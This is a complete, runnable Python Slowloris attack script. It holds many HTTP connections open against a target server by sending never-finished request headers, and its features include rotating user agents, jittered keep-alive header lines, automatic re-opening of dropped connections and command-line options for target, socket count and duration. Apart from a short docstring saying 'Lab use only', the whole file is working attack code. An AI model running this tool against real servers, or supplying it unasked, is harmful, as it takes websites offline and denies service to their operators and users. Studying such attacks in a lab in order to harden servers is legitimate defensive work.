"""Slowloris: hold many HTTP connections open with a never-finished request header.

  slowloris.py --target IP [--port 80] [--sockets 150] [--interval 12] [--duration 180]
               [--open-rate 10] [--seed N]
Opens --sockets connections (at most --open-rate new ones per second), each sends a partial GET
request, then every --interval s (+-30 %, seeded) one more bogus header line. Connections the
server drops are re-opened. Lab use only.
"""

import argparse
import random
import socket
import time

p = argparse.ArgumentParser()
p.add_argument("--target", required=True)
p.add_argument("--port", type=int, default=80)
p.add_argument("--sockets", type=int, default=150)
p.add_argument("--interval", type=float, default=12.0)
p.add_argument("--duration", type=float, default=180.0)
p.add_argument("--open-rate", type=float, default=10.0)
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
UAS = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Mozilla/5.0 (X11; Linux x86_64)",
       "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5)"]


def open_one() -> socket.socket | None:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    try:
        s.connect((a.target, a.port))
        s.sendall(f"GET /?{rng.randint(0, 99999)} HTTP/1.1\r\nHost: {a.target}\r\n"
                  f"User-Agent: {rng.choice(UAS)}\r\nAccept-language: en-US,en;q=0.5\r\n".encode())
        return s
    except OSError:
        s.close()
        return None


deadline = time.time() + a.duration
socks: list[socket.socket] = []
opened = reopened = 0
next_keepalive = time.time() + a.interval
while time.time() < deadline:
    # top up to --sockets, rate-limited
    budget = max(1, int(a.open_rate))
    while len(socks) < a.sockets and budget > 0 and time.time() < deadline:
        s = open_one()
        budget -= 1
        if s:
            socks.append(s)
            if opened >= a.sockets:
                reopened += 1
            opened += 1
    if time.time() >= next_keepalive:
        alive = []
        for s in socks:
            try:
                s.sendall(f"X-a: {rng.randint(1, 5000)}\r\n".encode())
                alive.append(s)
            except OSError:
                s.close()
        socks = alive
        next_keepalive = time.time() + a.interval * (1 + rng.uniform(-0.3, 0.3))
    time.sleep(1.0)
for s in socks:
    s.close()
print(f"slowloris: {opened} connections opened ({reopened} re-opened), {len(socks)} held at the end")
